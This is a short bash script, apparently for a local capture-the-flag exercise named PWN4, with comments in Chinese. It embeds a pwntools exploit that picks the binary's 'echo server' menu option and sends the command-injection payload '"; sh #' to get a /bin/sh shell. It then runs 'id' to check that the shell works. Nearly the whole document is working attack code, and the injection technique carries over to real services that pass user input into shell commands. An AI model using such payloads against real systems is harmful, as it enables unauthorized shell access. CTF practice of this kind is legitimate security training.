#!/usr/bin/env bash
# PWN4 本地验证: 命令注入拿 shell
cd /home/kali/ctf/PWN4
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='info')

io = process('./pwn4')
io.recvuntil(b"4. Exit")
io.sendline(b"2")                 # 2. echo server
io.recvuntil(b"echo items :")
io.send(b'"; sh #\x00')           # 命令注入: echo ""; sh #"  ->  spawn /bin/sh

io.sendline(b"echo INSIDE-SHELL; id")
io.sendline(b"exit")
data = io.recvall(timeout=3)
print(data.decode('latin-1'))
assert b"INSIDE-SHELL" in data, "shell not obtained!"
print("[+] PWN4 local shell verified")
PYEOF
